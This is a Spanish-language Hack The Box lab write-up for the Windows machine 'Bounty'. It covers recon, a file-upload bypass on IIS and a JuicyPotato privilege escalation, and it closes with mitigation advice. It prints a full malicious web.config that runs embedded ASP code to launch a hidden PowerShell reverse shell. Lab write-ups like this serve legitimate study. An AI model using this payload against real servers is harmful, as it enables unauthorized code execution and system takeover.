---
titulo: "Bounty"
fecha: 2026-11-30
plataforma: htb
so: windows
dificultad: Fácil
estado: publicado
tecnicas: [enumeracion-web, carga-de-archivos, web-config, rce, seimpersonate, juicypotato]
herramientas: [nmap, burpsuite, juicypotato, nc]
htb: "https://app.hackthebox.com/machines/Bounty"
---

# Bounty

[![Icono de la máquina Bounty en Hack The Box](capturas/bounty-icono.png){ .maquina-icono }](https://app.hackthebox.com/machines/Bounty)

## Resumen

Máquina **Windows** con un solo puerto: un **IIS / ASP.NET** que tiene un formulario de **subida de
archivos**. La subida filtra las extensiones, pero **no bloquea `web.config`**: subiendo un
`web.config` que registra un *handler* ASP y lleva código embebido, IIS lo ejecuta → **RCE** y shell
como el usuario de la web (flag de usuario). Para root, la máquina **no tiene *hotfixes*** y la cuenta
tiene el privilegio **`SeImpersonatePrivilege`**, así que con **JuicyPotato** se escala a
**`NT AUTHORITY\SYSTEM`**.

## Reconocimiento

Ping para ver el TTL (cercano a **128** → Windows):

![Ping y TTL](capturas/bounty-01-ping.png)

El escaneo muestra **un único puerto** abierto (el **80**, IIS):

![Puertos abiertos](capturas/bounty-02-puertos.png)

![Detección de versiones](capturas/bounty-03-versiones.png)

## Enumeración web

La web no tiene mucho a simple vista:

![Página principal](capturas/bounty-04-web.png)

![Más de la web](capturas/bounty-05-web2.png)

![Más de la web](capturas/bounty-06-web3.png)

Pero hay un **formulario de subida de archivos**:

![Formulario de subida](capturas/bounty-07-upload.png)

Subiendo un archivo cualquiera y mirando la petición con Burp, se ve la **tecnología** por detrás
(IIS / ASP.NET):

![Petición de la subida en Burp](capturas/bounty-08-burp.png)

![Versión y tecnología](capturas/bounty-09-tecnologia.png)

Hay varios CVE para la versión, pero ninguno concreto que encaje aquí.

## Explotación — Subida de `web.config` → RCE

Tras fuzzear sin encontrar qué extensiones acepta, el primer intento es subir una **webshell
camuflada como `.aspx`**:

![Intento de subir una webshell aspx](capturas/bounty-10-aspx.png)

![Payload aspx](capturas/bounty-11-aspx2.png)

Pero al subirla da **error** (la extensión está filtrada):

![Error al subir el aspx](capturas/bounty-12-error.png)

La pista está en que, en IIS, se puede subir un **`web.config`** (es como el `.htaccess` de Apache):
un `web.config` que registre un *handler* ASP **y además lleve el código embebido** sí se ejecuta.

![Preparando el web.config](capturas/bounty-13-webconfig.png)

![web.config con el payload](capturas/bounty-14-webconfig2.png)

Este es el `web.config` usado: declara un *handler* para `*.config` que lo procesa con `asp.dll`, y
debajo lleva el código ASP que lanza una *reverse shell* por PowerShell:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
   <system.webServer>
      <handlers accessPolicy="Read, Script, Write">
         <add name="web_config" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
      </handlers>
      <security>
         <requestFiltering>
            <fileExtensions>
               <remove fileExtension=".config" />
            </fileExtensions>
            <hiddenSegments>
               <remove segment="web.config" />
            </hiddenSegments>
         </requestFiltering>
      </security>
   </system.webServer>
</configuration>
<!--
<%
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -nop -w hidden -c ""<reverse shell a tu IP:puerto>""", 0, False
%>
-->
```

Al subirlo da **código 200** (funciona):

![La subida del web.config responde 200](capturas/bounty-15-upload-ok.png)

Visitando `http://<ip>/uploadedfiles/web.config` se ejecuta el payload y, con un *listener* a la
escucha, vuelve una shell. La flag de usuario:

```powershell
type C:\Users\merlin\Desktop\user.txt   # [censurada]
```

![Shell y flag de usuario](capturas/bounty-16-user-flag.png)

## Escalada de privilegios — SeImpersonate + JuicyPotato

Enumerando la máquina: **no se han aplicado *hotfixes*** y la cuenta tiene el privilegio
**`SeImpersonatePrivilege`**:

![Sin hotfixes y con SeImpersonate](capturas/bounty-17-seimpersonate.png)

![Más información del sistema](capturas/bounty-18-privesc.png)

Con `SeImpersonate`, la vía clásica es **JuicyPotato**: abusa de la suplantación de tokens para
ejecutar un comando como **`NT AUTHORITY\SYSTEM`**.

![Explotación con JuicyPotato](capturas/bounty-19-juicypotato.png)

Obtenemos shell como `SYSTEM` y con ella la flag de root:

```powershell
type C:\Users\Administrator\Desktop\root.txt   # [censurada]
```

![Flag de root como SYSTEM](capturas/bounty-20-root-flag.png)

![Máquina resuelta](capturas/bounty-21-solved.png)

## Mitigación

- **Subida de archivos / `web.config`:** la causa raíz es permitir subir ficheros al *web root* y que
  IIS los procese. Validar el tipo real del fichero, **bloquear `web.config`** (y cualquier fichero de
  configuración) en las subidas, y servir el directorio de subidas **sin permisos de ejecución**
  (`handlers` deshabilitados) y fuera del *web root*.
- **Parcheado:** la máquina no tenía *hotfixes*; mantener el sistema actualizado cierra muchas vías de
  escalada.
- **SeImpersonate / JuicyPotato:** el privilegio `SeImpersonatePrivilege` en cuentas de servicio es
  peligroso. Aplicar el mínimo privilegio a la cuenta del *pool* de IIS y mantener el sistema parcheado
  (las variantes de *Potato* dependen de servicios y versiones concretas).

## Lo que me costó / Lo que aprendí

Lo que me llevo de Bounty es el truco del **`web.config`**: me atasqué un buen rato probando subir
`.aspx` y fuzzeando extensiones sin éxito, hasta que recordé que en IIS el propio `web.config` es
ejecutable y sirve para **saltarse el filtro de subidas**. Es el equivalente al `.htaccess` de Apache,
y es un clásico que ahora no se me olvida: cuando una subida filtra extensiones en IIS, el
`web.config` es la vía.

En la escalada, la lección es mirar **privilegios y parches**: ver `SeImpersonatePrivilege` en un
`whoami /priv` y que no hay *hotfixes* es prácticamente una invitación a **JuicyPotato**. Reconocer
ese patrón (servicio con SeImpersonate → *Potato* → SYSTEM) es de lo más rentable en Windows.
